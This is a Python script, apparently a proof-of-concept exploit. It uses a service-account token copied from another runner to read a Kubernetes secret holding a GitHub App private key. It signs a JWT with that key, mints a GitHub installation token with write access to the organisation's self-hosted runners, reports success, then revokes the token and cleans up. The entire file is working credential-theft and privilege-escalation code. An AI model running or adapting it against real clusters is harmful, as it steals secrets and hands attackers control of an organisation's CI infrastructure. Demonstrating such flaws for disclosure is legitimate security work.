import base64
import json
import os
import shutil
import ssl
import subprocess
import tempfile
import time
import urllib.request
from pathlib import Path


def b64(value):
    return base64.urlsafe_b64encode(value).rstrip(b"=")


def main():
    root = Path(__file__).parent
    copied = root / "runner_sa"
    key_path = None
    installation_token = None
    try:
        runner_token = (copied / "token").read_bytes().strip()
        job_token = Path(
            "/var/run/secrets/kubernetes.io/serviceaccount/token"
        ).read_bytes().strip()
        if not runner_token or runner_token == job_token:
            raise RuntimeError("token boundary not crossed")
        namespace = (copied / "namespace").read_text().strip()
        context = ssl.create_default_context(cafile=str(copied / "ca.crt"))
        url = (
            "https://kubernetes.default.svc/api/v1/namespaces/"
            f"{namespace}/secrets/gh-app-credential"
        )
        request = urllib.request.Request(
            url, headers={"Authorization": f"Bearer {runner_token.decode()}"}
        )
        with urllib.request.urlopen(request, context=context) as response:
            secret = json.load(response)["data"]
        app_id = base64.b64decode(secret["github_app_id"]).decode()
        installation_id = base64.b64decode(
            secret["github_app_installation_id"]
        ).decode()
        private_key = base64.b64decode(secret["github_app_private_key"])
        now = int(time.time())
        header = b64(b'{"alg":"RS256","typ":"JWT"}')
        payload = b64(
            json.dumps(
                {"iat": now - 60, "exp": now + 540, "iss": app_id},
                separators=(",", ":"),
            ).encode()
        )
        message = header + b"." + payload
        with tempfile.NamedTemporaryFile(delete=False) as key_file:
            key_file.write(private_key)
            key_path = key_file.name
        os.chmod(key_path, 0o600)
        signature = subprocess.run(
            ["openssl", "dgst", "-sha256", "-sign", key_path],
            input=message,
            stdout=subprocess.PIPE,
            check=True,
        ).stdout
        jwt = message.decode() + "." + b64(signature).decode()
        request = urllib.request.Request(
            "https://api.github.com/app/installations/"
            f"{installation_id}/access_tokens",
            data=b"{}",
            method="POST",
            headers={
                "Accept": "application/vnd.github+json",
                "Authorization": f"Bearer {jwt}",
                "Content-Type": "application/json",
                "User-Agent": "test",
                "X-GitHub-Api-Version": "2022-11-28",
            },
        )
        with urllib.request.urlopen(request) as response:
            token_response = json.load(response)
        installation_token = token_response["token"]
        permissions = token_response["permissions"]
        success = (
            permissions.get("metadata") == "read"
            and permissions.get("organization_self_hosted_runners") == "write"
        )
        print(
            json.dumps(
                {
                    "runner_token_copied": True,
                    "runner_token_differs_from_job_token": True,
                    "gh_app_credential_read": True,
                    "installation_token_created": True,
                    "permissions": permissions,
                    "success": success,
                },
                sort_keys=True,
            )
        )
        if not success:
            raise RuntimeError("unexpected permissions")
    finally:
        if installation_token:
            request = urllib.request.Request(
                "https://api.github.com/installation/token",
                method="DELETE",
                headers={
                    "Accept": "application/vnd.github+json",
                    "Authorization": f"Bearer {installation_token}",
                    "User-Agent": "test",
                    "X-GitHub-Api-Version": "2022-11-28",
                },
            )
            urllib.request.urlopen(request).close()
        if key_path:
            Path(key_path).unlink(missing_ok=True)
        shutil.rmtree(copied, ignore_errors=True)


if __name__ == "__main__":
    main()
